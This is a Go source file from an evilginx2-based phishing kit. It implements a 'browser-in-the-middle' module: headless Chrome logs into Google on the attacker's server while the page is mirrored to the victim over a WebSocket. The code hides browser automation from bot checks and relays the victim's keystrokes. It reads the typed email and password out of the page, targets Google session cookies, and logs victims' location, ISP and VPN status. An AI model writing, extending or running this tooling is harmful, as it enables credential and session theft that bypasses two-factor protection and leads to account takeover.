package core

// Browser-in-the-middle: instead of proxying the provider, run headless Chrome
// on the box and mirror its page to the victim over a WebSocket. The browser
// talks to the real site from its own IP with its own fingerprint, so bot checks
// and device-bound sessions see a genuine browser rather than a rewritten one.
//
// The viewer receives the remote page's DOM and CSS (scripts stripped) and
// relays input back, so what the victim touches is a real document. A JPEG
// screencast is used as a fallback when the DOM cannot be captured.
//
// One Chrome per session, capped, idle reaped. Credentials and cookies are read
// back out of the page itself.

import (
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"time"

	"github.com/gorilla/websocket"
	"github.com/kgretzky/evilginx2/database"
	"github.com/kgretzky/evilginx2/log"
)

const (
	bitmWSPath      = "/__bitm/ws"
	bitmMaxSessions = 3
	bitmIdleGrace   = 3 * time.Minute
	bitmMaxLife     = 25 * time.Minute
	bitmWidth       = 1280
	bitmHeight      = 800
)

// bitmChromeCandidates are tried in order; the first found wins.
var bitmChromeCandidates = []string{"google-chrome-stable", "google-chrome", "chromium", "chromium-browser"}

var bitmUpgrader = websocket.Upgrader{
	ReadBufferSize:  1024,
	WriteBufferSize: 1 << 16,
	CheckOrigin:     func(r *http.Request) bool { return true },
}

var bitmHTTPClient = &http.Client{Timeout: 3 * time.Second}

var bitmAuthCookieNames = map[string]bool{
	"__Secure-1PSID": true,
	"__Secure-3PSID": true,
	"SID":            true,
}

func bitmChromePath() string {
	for _, name := range bitmChromeCandidates {
		if p, err := exec.LookPath(name); err == nil {
			return p
		}
	}
	return ""
}

type BitmManager struct {
	p        *HttpProxy
	mu       sync.Mutex
	sessions map[string]*BitmSession
	max      int
}

func NewBitmManager(p *HttpProxy) *BitmManager {
	m := &BitmManager{p: p, sessions: make(map[string]*BitmSession), max: bitmMaxSessions}
	// browsers left behind by an unclean shutdown keep ~200MB each
	if out, err := exec.Command("pkill", "-f", "bitm-chrome-").Output(); err == nil && len(out) == 0 {
	}
	go m.reap()
	return m
}

// ServeHTTP serves the shell page, or upgrades the WebSocket that drives a
// browser. Everything on a bitm host goes to the shell; the victim's address
// bar keeps the lure path while the real page is rendered in a canvas.
func (m *BitmManager) ServeHTTP(w http.ResponseWriter, r *http.Request, pl *Phishlet) {
	if r.URL.Path == bitmWSPath {
		m.serveWS(w, r, pl)
		return
	}
	if r.URL.Path == "/favicon.ico" {
		w.WriteHeader(http.StatusNoContent)
		return
	}
	if r.Method != http.MethodGet && r.Method != http.MethodHead {
		w.WriteHeader(http.StatusMethodNotAllowed)
		return
	}
	w.Header().Set("Content-Type", "text/html; charset=utf-8")
	w.Header().Set("Cache-Control", "no-store")
	w.Header().Set("X-Robots-Tag", "noindex, nofollow")
	_, _ = w.Write([]byte(bitmShellHTML))
}

func (m *BitmManager) serveWS(w http.ResponseWriter, r *http.Request, pl *Phishlet) {
	var bs *BitmSession
	if tok := r.URL.Query().Get("t"); tok != "" {
		bs = m.get(tok)
	}
	log.Debug("bitm ws: resume=%v", bs != nil)
	if bs == nil {
		var err error
		bs, err = m.create(r, pl)
		if err != nil {
			log.Warning("bitm ws: %v", err)
			w.Header().Set("Content-Type", "application/json")
			w.WriteHeader(http.StatusServiceUnavailable)
			_, _ = w.Write([]byte(`{"t":"busy"}`))
			return
		}
	}
	conn, err := bitmUpgrader.Upgrade(w, r, nil)
	if err != nil {
		log.Error("bitm: upgrade: %v", err)
		bs.close()
		return
	}
	log.Important("bitm: upgraded %s", bs.token)
	bs.attach(conn)
	bs.start()
}

func (m *BitmManager) get(token string) *BitmSession {
	m.mu.Lock()
	defer m.mu.Unlock()
	s := m.sessions[token]
	if s != nil {
		select {
		case <-s.done:
			delete(m.sessions, token)
			return nil
		default:
		}
	}
	return s
}

func (m *BitmManager) remove(token string) {
	m.mu.Lock()
	delete(m.sessions, token)
	m.mu.Unlock()
}

// create reserves a slot, evicting the least recently used idle browser if the
// box is full. Without the cap a handful of curious visitors exhausts RAM.
func (m *BitmManager) create(r *http.Request, pl *Phishlet) (*BitmSession, error) {
	m.mu.Lock()
	if len(m.sessions) >= m.max {
		// prefer a session nobody is watching, else take the stalest one: the
		// viewer reconnects on its own, a 503 on the other hand is a dead end
		pick := func(onlyIdle bool) *BitmSession {
			var v *BitmSession
			var vs time.Time
			for _, s := range m.sessions {
				n, seen, _ := s.stats()
				if onlyIdle && n > 0 {
					continue
				}
				if v == nil || seen.Before(vs) {
					v, vs = s, seen
				}
			}
			return v
		}
		victim := pick(true)
		if victim == nil {
			victim = pick(false)
		}
		if victim != nil {
			// drop the entry first: close() is idempotent and may pass through
			// its once-guard without removing an already-dead session
			m.mu.Unlock()
			m.remove(victim.token)
			victim.close()
			m.mu.Lock()
		}
		if len(m.sessions) >= m.max {
			m.mu.Unlock()
			return nil, fmt.Errorf("all browser slots busy")
		}
	}

	bs := &BitmSession{
		token:    GenRandomToken(),
		pl:       pl,
		mgr:      m,
		clients:  make(map[*websocket.Conn]chan []byte),
		pending:  make(map[int64]chan json.RawMessage),
		created:  time.Now(),
		lastSeen: time.Now(),
		done:     make(chan struct{}),
		started:  make(chan struct{}),
	}
	if sid, err := m.newEngineSession(pl, r); err == nil {
		bs.sid = sid
	}
	m.sessions[bs.token] = bs
	m.mu.Unlock()
	return bs, nil
}

// newEngineSession records the visit in the normal session store so the panel,
// capture and download all work exactly as for a proxied visit.
func (m *BitmManager) newEngineSession(pl *Phishlet, r *http.Request) (string, error) {
	s, err := NewSession(pl.Name)
	if err != nil {
		return "", err
	}
	remoteAddr, _, _ := net.SplitHostPort(r.RemoteAddr)

	var lure *Lure
	if lp := r.URL.Query().Get("p"); lp != "" {
		if u, perr := url.Parse(lp); perr == nil {
			l, _, lerr := m.p.cfg.FindLureByPath(r.Host, u.Path)
			if lerr != nil {
				// the socket may arrive on the bitm transport host, not the
				// phishlet's own host
				l, _, lerr = m.p.cfg.FindLureByPath(pl.GetLandingPhishHost(), u.Path)
			}
			if lerr == nil {
				lure = l
				m.p.extractParams(s, u)
			}
		}
	}

	m.p.session_mtx.Lock()
	sid := m.p.last_sid
	m.p.last_sid++
	m.p.session_mtx.Unlock()

	if m.p.geoIP != nil {
		geo := m.p.geoIP.Lookup(remoteAddr)
		if geo.CountryISOCode != "" {
			s.SetCustom("geo_country_code", geo.CountryISOCode)
			s.SetCustom("geo_country_name", geo.CountryName)
			s.SetCustom("geo_city_name", geo.CityName)
			s.SetCustom("geo_latitude", fmt.Sprintf("%.4f", geo.Latitude))
			s.SetCustom("geo_longitude", fmt.Sprintf("%.4f", geo.Longitude))
			s.SetCustom("geo_isp", geo.ISP)
			if geo.IsVPN {
				s.SetCustom("geo_vpn", "true")
			}
			if geo.IsProxy {
				s.SetCustom("geo_proxy", "true")
			}
		}
	}

	log.Important("[%d] [%s] bitm visitor: %s (%s)", sid, pl.Name, r.Header.Get("User-Agent"), remoteAddr)
	m.p.sessions[s.Id] = s
	m.p.sids[s.Id] = sid

	base := r.Host
	// the socket arrives on the transport host; report the link the victim used
	if strings.HasPrefix(strings.ToLower(base), "bitm.") {
		if lh := pl.GetLandingPhishHost(); lh != "" {
			base = lh
		}
	}
	path := r.URL.RequestURI()
	if lure != nil && lure.Path != "" {
		path = lure.Path
	}
	landing := "https://" + base + path
	if err := m.p.db.CreateSession(s.Id, pl.Name, landing, r.Header.Get("User-Agent"), remoteAddr); err != nil {
		log.Error("database: %v", err)
	}
	s.RemoteAddr = remoteAddr
	s.UserAgent = r.Header.Get("User-Agent")
	s.PhishLure = lure
	return s.Id, nil
}

func (m *BitmManager) reap() {
	t := time.NewTicker(20 * time.Second)
	defer t.Stop()
	for range t.C {
		m.mu.Lock()
		list := make([]*BitmSession, 0, len(m.sessions))
		for _, s := range m.sessions {
			list = append(list, s)
		}
		m.mu.Unlock()
		for _, s := range list {
			n, seen, created := s.stats()
			if (n == 0 && time.Since(seen) > bitmIdleGrace) || time.Since(created) > bitmMaxLife {
				s.close()
			}
		}
	}
}

type BitmSession struct {
	token string
	sid   string
	pl    *Phishlet
	mgr   *BitmManager

	mu       sync.Mutex
	clients  map[*websocket.Conn]chan []byte
	lastSeen time.Time

	created time.Time
	done    chan struct{}
	once    sync.Once
	started chan struct{}
	startOn sync.Once

	page      *websocket.Conn
	sessionID string
	wmu       sync.Mutex
	cmdID     int64
	pending   map[int64]chan json.RawMessage
	pendMu    sync.Mutex

	cmd         *exec.Cmd
	userDataDir string

	frameMu    sync.Mutex
	frame      string
	fw, fh     int
	authOnce   sync.Once
	cookieSnap string
	lastUser   string
	lastPass   string

	snapMu   sync.Mutex
	snap     string
	lastURL  string
	lastSig  string
	snapBusy bool
	castOn   bool
}

func (b *BitmSession) start() {
	b.startOn.Do(func() {
		close(b.started)
		go b.run()
	})
}

func (b *BitmSession) stats() (int, time.Time, time.Time) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return len(b.clients), b.lastSeen, b.created
}

func (b *BitmSession) attach(c *websocket.Conn) {
	ch := make(chan []byte, 8)
	b.mu.Lock()
	b.clients[c] = ch
	b.lastSeen = time.Now()
	b.mu.Unlock()

	hello, _ := json.Marshal(map[string]any{"t": "hello", "token": b.token})
	ch <- hello

	// a returning viewer gets the current page immediately
	b.snapMu.Lock()
	if b.snap != "" {
		pg, _ := json.Marshal(map[string]any{"t": "page", "u": b.lastURL, "h": b.snap})
		ch <- pg
	}
	b.snapMu.Unlock()

	b.frameMu.Lock()
	if b.frame != "" {
		f, _ := json.Marshal(map[string]any{"t": "f", "w": b.fw, "h": b.fh, "d": b.frame})
		ch <- f
	}
	b.frameMu.Unlock()

	go b.writeClient(c, ch)
	go b.readClient(c)
	log.Debug("bitm: attached %s clients=%d", b.sid, len(b.clients))
}

func (b *BitmSession) detach(c *websocket.Conn) {
	b.mu.Lock()
	ch, ok := b.clients[c]
	if ok {
		delete(b.clients, c)
		close(ch)
		b.lastSeen = time.Now()
	}
	b.mu.Unlock()
	if ok {
		_ = c.Close()
		log.Debug("bitm: detached %s", b.sid)
	}
}

func (b *BitmSession) writeClient(c *websocket.Conn, ch chan []byte) {
	for msg := range ch {
		if err := c.WriteMessage(websocket.TextMessage, msg); err != nil {
			log.Error("bitm: client write: %v", err)
			return
		}
	}
}

func (b *BitmSession) broadcast(v any) {
	msg, err := json.Marshal(v)
	if err != nil {
		return
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	for _, ch := range b.clients {
		select {
		case ch <- msg:
		default:
			// slow client: drop the oldest frame, the newest matters
			select {
			case <-ch:
			default:
			}
			select {
			case ch <- msg:
			default:
			}
		}
	}
}

type bitmMsg struct {
	T    string  `json:"t"`
	A    string  `json:"a"`
	X    float64 `json:"x"`
	Y    float64 `json:"y"`
	W    int     `json:"w"`
	H    int     `json:"h"`
	D    float64 `json:"d"`
	K    string  `json:"k"`
	C    string  `json:"c"`
	VK   int     `json:"vk"`
	Mod  int     `json:"mod"`
	Text string  `json:"text"`
	User string  `json:"user"`
	Pass string  `json:"pass"`
}

func (b *BitmSession) readClient(c *websocket.Conn) {
	defer b.detach(c)
	for {
		_, data, err := c.ReadMessage()
		if err != nil {
			log.Debug("bitm: client read: %v", err)
			return
		}
		b.mu.Lock()
		b.lastSeen = time.Now()
		b.mu.Unlock()

		var m bitmMsg
		if json.Unmarshal(data, &m) != nil {
			continue
		}
		b.handleMsg(&m)
	}
}

func (b *BitmSession) clickAt(x, y float64) {
	base := map[string]any{"x": x, "y": y, "button": "left", "clickCount": 1}
	pressed := map[string]any{"type": "mousePressed", "buttons": 1}
	released := map[string]any{"type": "mouseReleased", "buttons": 0}
	for k, v := range base {
		pressed[k] = v
		released[k] = v
	}
	b.call("Input.dispatchMouseEvent", pressed)
	b.call("Input.dispatchMouseEvent", released)
}

// clickSelector clicks a visible element's centre, so the remote page sees a
// real (trusted) mouse event rather than a synthetic .click().
func (b *BitmSession) clickSelector(sel string) bool {
	raw := b.evalJSON(`(function(){
		function vis(s){var l=document.querySelectorAll(s);for(var i=0;i<l.length;i++){
			var b=l[i].getBoundingClientRect();if(b.width&&b.height)return l[i]}return null}
		var e=vis(` + strconv.Quote(sel) + `);
		if(!e)return"";
		var r=e.getBoundingClientRect();
		return JSON.stringify({x:r.left+r.width/2,y:r.top+r.height/2})})()`)
	var p struct {
		X float64 `json:"x"`
		Y float64 `json:"y"`
	}
	if raw == "" || json.Unmarshal([]byte(raw), &p) != nil {
		return false
	}
	b.clickAt(p.X, p.Y)
	return true
}

// clickNamed finds a visible control by its label; Google's ids are not stable
// across pages, the wording is.
func (b *BitmSession) clickNamed(re string) {
	raw := b.evalJSON(`(function(){
		var els=document.querySelectorAll("button,[role=button]");
		for(var i=0;i<els.length;i++){var e=els[i],b=e.getBoundingClientRect();
			if(!b.width)continue;
			if(new RegExp(` + strconv.Quote(re) + `,"i").test((e.innerText||"").trim()))
				return JSON.stringify({x:b.left+b.width/2,y:b.top+b.height/2})}
		return""})()`)
	var p struct {
		X float64 `json:"x"`
		Y float64 `json:"y"`
	}
	if raw == "" || json.Unmarshal([]byte(raw), &p) != nil {
		return
	}
	b.clickAt(p.X, p.Y)
}

// setField writes a value the way a user would: native setter plus input and
// change events, so the page's own validation and button enabling run. Only a
// visible field is used; providers keep their previous form in the DOM.
func (b *BitmSession) setField(sel, val string) bool {
	raw := b.evalJSON(`(function(){
		var l=document.querySelectorAll(` + strconv.Quote(sel) + `),e=null;
		for(var i=0;i<l.length;i++){var b=l[i].getBoundingClientRect();if(b.width&&b.height){e=l[i];break}}
		if(!e)return"0";e.focus();
		var d=Object.getOwnPropertyDescriptor(HTMLInputElement.prototype,"value");
		d.set.call(e,` + strconv.Quote(val) + `);
		e.dispatchEvent(new Event("input",{bubbles:true}));e.dispatchEvent(new Event("change",{bubbles:true}));
		return"1"})()`)
	return raw == "1"
}

// submit relays one step: fill whichever field the page is showing, then press
// its primary button. The refresh after the pause is what exposes Google's
// error text (or the next page) to the viewer.
func (b *BitmSession) submit(user, pass string) {
	switch {
	case user != "":
		if b.setField("#identifierId, input[type=email]", user) {
			if !b.clickSelector("#identifierNext") {
				b.clickNamed("^(next|sign in|continue)$")
			}
		}
	case pass != "":
		if b.setField("input[type=password]", pass) {
			if !b.clickSelector("#passwordNext") {
				b.clickNamed("^(next|sign in|continue)$")
			}
		}
	}
	go func() {
		time.Sleep(1500 * time.Millisecond)
		b.pushSnapshot()
	}()
}

// burst refreshes the mirror a few times after an interaction: provider pages
// are single-page, so neither the URL nor the poll reliably marks a step.
func (b *BitmSession) burst() {
	for i := 0; i < 8; i++ {
		select {
		case <-b.done:
			return
		case <-time.After(900 * time.Millisecond):
		}
		b.pushSnapshot()
	}
}

func bitmButton(n int) string {
	switch n {
	case 1:
		return "middle"
	case 2:
		return "right"
	}
	return "left"
}

func (b *BitmSession) handleMsg(m *bitmMsg) {
	switch m.T {
	case "size":
		if m.W > 0 && m.H > 0 {
			b.call("Emulation.setDeviceMetricsOverride", map[string]any{
				"width": m.W, "height": m.H, "deviceScaleFactor": 1, "mobile": false,
			})
		}
	case "click":
		b.clickAt(m.X, m.Y)
		go b.burst()
	case "scroll":
		b.call("Runtime.evaluate", map[string]any{
			"expression": fmt.Sprintf("window.scrollTo(0,%d)", int(m.Y)),
		})
	case "w":
		b.call("Input.dispatchMouseEvent", map[string]any{
			"type": "mouseWheel", "x": m.X, "y": m.Y, "deltaX": 0, "deltaY": m.D,
		})
	case "submit":
		b.submit(m.User, m.Pass)
	case "k":
		base := map[string]any{
			"key":                   m.K,
			"code":                  m.C,
			"windowsVirtualKeyCode": m.VK,
			"nativeVirtualKeyCode":  m.VK,
			"modifiers":             m.Mod,
		}
		if m.A == "up" {
			base["type"] = "keyUp"
			b.call("Input.dispatchKeyEvent", base)
			return
		}
		base["type"] = "rawKeyDown"
		b.call("Input.dispatchKeyEvent", base)
		if len([]rune(m.K)) == 1 && m.Mod&3 == 0 {
			b.call("Input.dispatchKeyEvent", map[string]any{
				"type": "char", "key": m.K, "text": m.K, "unmodifiedText": m.K,
				"modifiers": m.Mod,
			})
		}
	case "p":
		b.call("Input.insertText", map[string]any{"text": m.Text})
	}
}

func (b *BitmSession) frameConn() *websocket.Conn { return b.page }

func (b *BitmSession) write(v any) {
	b.wmu.Lock()
	defer b.wmu.Unlock()
	if b.page == nil {
		return
	}
	if b.sessionID != "" {
		if m, ok := v.(map[string]any); ok {
			m["sessionId"] = b.sessionID
		}
	}
	_ = b.page.WriteJSON(v)
}

func (b *BitmSession) call(method string, params any) {
	m := map[string]any{"id": atomic.AddInt64(&b.cmdID, 1), "method": method}
	if params != nil {
		m["params"] = params
	}
	b.write(m)
}

func (b *BitmSession) request(method string, params any, timeout time.Duration) (json.RawMessage, error) {
	if b.frameConn() == nil {
		return nil, fmt.Errorf("no target")
	}
	id := atomic.AddInt64(&b.cmdID, 1)
	ch := make(chan json.RawMessage, 1)
	b.pendMu.Lock()
	b.pending[id] = ch
	b.pendMu.Unlock()
	defer func() {
		b.pendMu.Lock()
		delete(b.pending, id)
		b.pendMu.Unlock()
	}()
	m := map[string]any{"id": id, "method": method}
	if params != nil {
		m["params"] = params
	}
	b.write(m)
	select {
	case raw := <-ch:
		return raw, nil
	case <-time.After(timeout):
		return nil, fmt.Errorf("timeout")
	case <-b.done:
		return nil, fmt.Errorf("closed")
	}
}

func (b *BitmSession) eval(expr string) string {
	raw, err := b.request("Runtime.evaluate", map[string]any{
		"expression": expr, "returnByValue": true,
	}, 4*time.Second)
	if err != nil {
		return ""
	}
	var out struct {
		Result struct {
			Value string `json:"value"`
		} `json:"result"`
	}
	if json.Unmarshal(raw, &out) != nil {
		return ""
	}
	return out.Result.Value
}

func (b *BitmSession) evalJSON(expr string) string { return b.eval(expr) }

var (
	bitmScriptRe  = regexp.MustCompile(`(?is)<script\b[^>]*>.*?</script>`)
	bitmLinkRe    = regexp.MustCompile(`(?is)<link\b[^>]*>`)
	bitmBaseRe    = regexp.MustCompile(`(?is)<base\b[^>]*>`)
	bitmHeadRe    = regexp.MustCompile(`(?is)<head\b[^>]*>`)
	bitmCSPRe     = regexp.MustCompile(`(?is)<meta\b[^>]*http-equiv=["']?content-security-policy["']?[^>]*>`)
	bitmCommentRe = regexp.MustCompile(`(?s)<!--.*?-->`)
)

const bitmSnapLimit = 8 << 20

// mirrorHTML turns the remote document into something safe to inject: scripts
// out (they would run in the wrong origin), scripts-only preloads out, comments
// out to save bytes, and an absolute base so the vendor's CSS and images still
// load from the vendor.
func bitmMirrorHTML(html, pageURL string) string {
	origin := ""
	if u, err := url.Parse(pageURL); err == nil && u.Scheme != "" {
		origin = u.Scheme + "://" + u.Host + "/"
	}
	html = bitmScriptRe.ReplaceAllString(html, "")
	html = bitmCommentRe.ReplaceAllString(html, "")
	html = bitmCSPRe.ReplaceAllString(html, "")
	html = bitmLinkRe.ReplaceAllStringFunc(html, func(tag string) string {
		l := strings.ToLower(tag)
		if strings.Contains(l, `as="script"`) || strings.Contains(l, "modulepreload") {
			return ""
		}
		return tag
	})
	html = bitmBaseRe.ReplaceAllString(html, "")
	if origin != "" {
		if loc := bitmHeadRe.FindStringIndex(html); loc != nil {
			base := `<base href="` + origin + `">`
			html = html[:loc[1]] + base + html[loc[1]:]
		}
	}
	if len(html) > bitmSnapLimit {
		html = html[:bitmSnapLimit]
	}
	return html
}

// pushSnapshot captures the live DOM and hands it to the viewers. It is also
// the step boundary: a new URL means the login moved on.
func (b *BitmSession) pushSnapshot() {
	b.snapMu.Lock()
	if b.snapBusy {
		b.snapMu.Unlock()
		return
	}
	b.snapBusy = true
	b.snapMu.Unlock()
	defer func() {
		b.snapMu.Lock()
		b.snapBusy = false
		b.snapMu.Unlock()
	}()

	meta := b.evalJSON(`(function(){document.querySelectorAll('a[target]').forEach(function(a){a.removeAttribute('target')});` +
		`window.scrollTo(0,0);return JSON.stringify({u:location.href,t:document.title,` +
		`n:document.querySelectorAll('input').length,l:document.body?document.body.innerText.length:0})})()`)
	if meta == "" {
		log.Debug("bitm: snapshot: no meta")
		b.startCast()
		return
	}
	var m struct {
		U string `json:"u"`
		T string `json:"t"`
		N int    `json:"n"`
		L int    `json:"l"`
	}
	if json.Unmarshal([]byte(meta), &m) != nil || m.U == "" || m.U == "about:blank" {
		log.Debug("bitm: snapshot: bad meta %q", meta)
		return
	}
	sig := fmt.Sprintf("%s|%d|%d", m.U, m.N, m.L)
	if sig == b.lastSig {
		return
	}

	root, err := b.request("DOM.getDocument", map[string]any{"depth": 0}, 10*time.Second)
	if err != nil {
		log.Debug("bitm: snapshot: getDocument: %v", err)
		b.startCast()
		return
	}
	var doc struct {
		Root struct {
			NodeID int `json:"nodeId"`
		} `json:"root"`
	}
	if json.Unmarshal(root, &doc) != nil || doc.Root.NodeID == 0 {
		return
	}

	raw, err := b.request("DOM.getOuterHTML", map[string]any{
		"nodeId": doc.Root.NodeID, "includeShadowTree": "all",
	}, 20*time.Second)
	if err != nil {
		raw, err = b.request("DOM.getOuterHTML", map[string]any{"nodeId": doc.Root.NodeID}, 20*time.Second)
	}
	if err != nil {
		b.startCast()
		return
	}
	var out struct {
		HTML string `json:"outerHTML"`
	}
	if json.Unmarshal(raw, &out) != nil || out.HTML == "" {
		return
	}

	html := bitmMirrorHTML(out.HTML, m.U)
	b.snapMu.Lock()
	b.snap, b.lastURL, b.lastSig = html, m.U, sig
	b.snapMu.Unlock()
	b.broadcast(map[string]any{"t": "page", "u": m.U, "h": html})
}

// startCast falls back to pixel streaming when the DOM cannot be captured.
func (b *BitmSession) startCast() {
	b.snapMu.Lock()
	already := b.castOn
	b.castOn = true
	b.snapMu.Unlock()
	if already {
		return
	}
	log.Warning("bitm: falling back to screencast")
	b.call("Page.startScreencast", map[string]any{
		"format": "jpeg", "quality": 85,
		"maxWidth": bitmWidth, "maxHeight": bitmHeight,
		"everyNthFrame": 2,
	})
	b.broadcast(map[string]any{"t": "cast"})
}

// waitReady blocks until the document has content, so the first snapshot is not
// the empty shell.
func (b *BitmSession) waitReady() {
	for i := 0; i < 60; i++ {
		st := b.evalJSON(`(function(){return document.readyState+"|"+` +
			`(document.body?document.body.children.length:0)})()`)
		if st == "complete|0" || strings.HasPrefix(st, "interactive|") || strings.HasPrefix(st, "complete|") {
			if !strings.HasSuffix(st, "|0") || i > 8 {
				return
			}
		}
		select {
		case <-b.done:
			return
		case <-time.After(250 * time.Millisecond):
		}
	}
}

func (b *BitmSession) run() {
	defer b.close()

	if err := b.launch(); err != nil {
		log.Error("bitm: launch: %v", err)
		b.broadcast(map[string]any{"t": "err", "m": "The browser could not be started."})
		return
	}

	var browserWS string
	{
		var err error
		browserWS, err = b.waitDevTools(45 * time.Second)
		if err != nil {
			log.Error("bitm: devtools: %v", err)
			b.broadcast(map[string]any{"t": "err", "m": "The browser did not start in time."})
			return
		}
	}

	page, err := b.dialPage(browserWS)
	if err != nil {
		log.Error("bitm: devtools: %v", err)
		b.broadcast(map[string]any{"t": "err", "m": "The browser did not expose a page."})
		return
	}
	b.page = page

	b.call("Page.enable", nil)
	b.call("Network.enable", nil)
	b.call("DOM.enable", nil)
	b.call("Page.navigate", map[string]any{"url": b.startURL()})
	b.broadcast(map[string]any{"t": "ready"})
	go func() {
		b.waitReady()
		b.pushSnapshot()
	}()

	t := time.NewTicker(2 * time.Second)
	defer t.Stop()
	for {
		select {
		case <-b.done:
			return
		case <-t.C:
			b.poll()
		}
	}
}

func (b *BitmSession) startURL() string {
	if b.pl != nil && b.pl.login.domain != "" {
		p := b.pl.login.path
		if p == "" {
			p = "/"
		}
		return "https://" + b.pl.login.domain + p
	}
	return "https://accounts.google.com/"
}

func (b *BitmSession) launch() error {
	bin := bitmChromePath()
	if bin == "" {
		return fmt.Errorf("chrome binary not found")
	}
	b.userDataDir = filepath.Join(os.TempDir(), "bitm-chrome-"+b.token)
	if err := os.MkdirAll(b.userDataDir, 0o700); err != nil {
		return err
	}

	args := []string{
		"--headless=new",
		"--remote-debugging-port=0",
		"--remote-allow-origins=*",
		"--user-data-dir=" + b.userDataDir,
		"--no-sandbox",
		"--no-first-run",
		"--no-default-browser-check",
		"--disable-dev-shm-usage",
		"--disable-extensions",
		"--disable-sync",
		"--disable-background-networking",
		"--disable-background-timer-throttling",
		"--disable-backgrounding-occluded-windows",
		"--disable-renderer-backgrounding",
		"--disable-features=Translate,TranslateUI,MediaRouter,OptimizationHints",
		"--disable-blink-features=AutomationControlled",
		"--js-flags=--max-old-space-size=256",
		"--renderer-process-limit=1",
		"--disk-cache-size=33554432",
		"--metrics-recording-only",
		"--mute-audio",
		"--hide-scrollbars",
		"--force-device-scale-factor=1",
		"--window-size=1280,800",
		"--lang=en-US",
		"--user-agent=Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/158.0.0.0 Safari/537.36",
		"about:blank",
	}
	b.cmd = exec.Command(bin, args...)
	b.cmd.SysProcAttr = bitmSysProcAttr()
	stderr, err := b.cmd.StderrPipe()
	if err != nil {
		return err
	}
	if stdout, err := b.cmd.StdoutPipe(); err == nil {
		go io.Copy(io.Discard, stdout)
	}
	if err := b.cmd.Start(); err != nil {
		return err
	}
	go func() { _, _ = io.Copy(io.Discard, stderr) }()
	return nil
}

// waitDevTools reads the chosen debugging port from the profile rather than
// scraping stderr: recent Chrome builds do not always print the listen URL.
func (b *BitmSession) waitDevTools(timeout time.Duration) (string, error) {
	path := filepath.Join(b.userDataDir, "DevToolsActivePort")
	deadline := time.Now().Add(timeout)
	for time.Now().Before(deadline) {
		if data, err := os.ReadFile(path); err == nil {
			lines := strings.Split(strings.TrimSpace(string(data)), "\n")
			if len(lines) > 0 && strings.TrimSpace(lines[0]) != "" {
				ws := "ws://127.0.0.1:" + strings.TrimSpace(lines[0])
				if len(lines) > 1 && strings.HasPrefix(strings.TrimSpace(lines[1]), "/") {
					ws += strings.TrimSpace(lines[1])
				}
				return ws, nil
			}
		}
		select {
		case <-b.done:
			return "", fmt.Errorf("closed")
		case <-time.After(100 * time.Millisecond):
		}
	}
	return "", fmt.Errorf("devtools port not ready")
}

// dialPage attaches to the browser endpoint and creates its own page target.
// Going through /json/list is timing dependent: right after launch there may be
// no page yet, and /json/new occasionally answers without a ws url.
func (b *BitmSession) dialPage(browserWS string) (*websocket.Conn, error) {
	conn, _, err := websocket.DefaultDialer.Dial(browserWS, nil)
	if err != nil {
		return nil, err
	}
	b.page = conn
	// the reader has to be running before the first browser-level command,
	// otherwise the response is never collected
	go b.readCDP(conn)

	res, err := b.request("Target.createTarget", map[string]any{"url": "about:blank"}, 10*time.Second)
	if err != nil {
		return conn, err
	}
	var created struct {
		TargetID string `json:"targetId"`
	}
	if json.Unmarshal(res, &created) != nil || created.TargetID == "" {
		return conn, fmt.Errorf("createTarget failed")
	}
	res, err = b.request("Target.attachToTarget", map[string]any{
		"targetId": created.TargetID, "flatten": true,
	}, 10*time.Second)
	if err != nil {
		return conn, err
	}
	var at struct {
		SessionID string `json:"sessionId"`
	}
	if json.Unmarshal(res, &at) != nil || at.SessionID == "" {
		return conn, fmt.Errorf("attachToTarget failed")
	}
	b.sessionID = at.SessionID
	return conn, nil
}

func (b *BitmSession) readCDP(c *websocket.Conn) {
	for {
		_, data, err := c.ReadMessage()
		if err != nil {
			return
		}
		var msg struct {
			ID     int64           `json:"id"`
			Method string          `json:"method"`
			Params json.RawMessage `json:"params"`
			Result json.RawMessage `json:"result"`
		}
		if json.Unmarshal(data, &msg) != nil {
			continue
		}
		if msg.ID != 0 {
			b.pendMu.Lock()
			ch := b.pending[msg.ID]
			b.pendMu.Unlock()
			if ch != nil {
				select {
				case ch <- msg.Result:
				default:
				}
			}
			continue
		}
		switch msg.Method {
		case "Page.screencastFrame":
			var f struct {
				Data     string `json:"data"`
				Metadata struct {
					W int `json:"deviceWidth"`
					H int `json:"deviceHeight"`
				} `json:"metadata"`
				SessionID int `json:"sessionId"`
			}
			if json.Unmarshal(msg.Params, &f) != nil || f.Data == "" {
				continue
			}
			w, h := f.Metadata.W, f.Metadata.H
			if w <= 0 || h <= 0 {
				w, h = bitmWidth, bitmHeight
			}
			b.frameMu.Lock()
			b.frame, b.fw, b.fh = f.Data, w, h
			b.frameMu.Unlock()
			b.broadcast(map[string]any{"t": "f", "w": w, "h": h, "d": f.Data})
			b.call("Page.screencastFrameAck", map[string]any{"sessionId": f.SessionID})
		case "Page.frameNavigated":
			var p struct {
				Frame struct {
					URL string `json:"url"`
				} `json:"frame"`
			}
			if json.Unmarshal(msg.Params, &p) == nil && p.Frame.URL != "" {
				b.broadcast(map[string]any{"t": "url", "u": p.Frame.URL})
			}
		}
	}
}

// poll reads the page state back out of the browser: typed values and cookies,
// and refreshes the mirror.
func (b *BitmSession) poll() {
	b.pollFields()
	b.pollCookies()
	// signature gated, so this costs nothing until the page changes; it is what
	// makes late content (the 2FA number, error text) appear without a reload
	b.pushSnapshot()
}

func (b *BitmSession) pollFields() {
	raw := b.eval(`(function(){
		var e = document.querySelector('#identifierId, input[type=email]');
		var p = document.querySelector('input[type=password]');
		return JSON.stringify({u: e ? e.value : '', p: p ? p.value : ''});
	})()`)
	if raw == "" {
		return
	}
	var st struct {
		U string `json:"u"`
		P string `json:"p"`
	}
	if json.Unmarshal([]byte(raw), &st) != nil {
		return
	}
	s := b.mgr.p.sessions[b.sid]
	if s == nil {
		return
	}
	if st.U != "" && st.U != b.lastUser && strings.Contains(st.U, "@") {
		b.lastUser = st.U
		b.mgr.p.setSessionUsername(b.sid, st.U)
		if err := b.mgr.p.db.SetSessionUsername(b.sid, st.U); err != nil {
			log.Error("database: %v", err)
		}
		b.mgr.p.promoteStage(b.sid, database.StageEmail)
	}
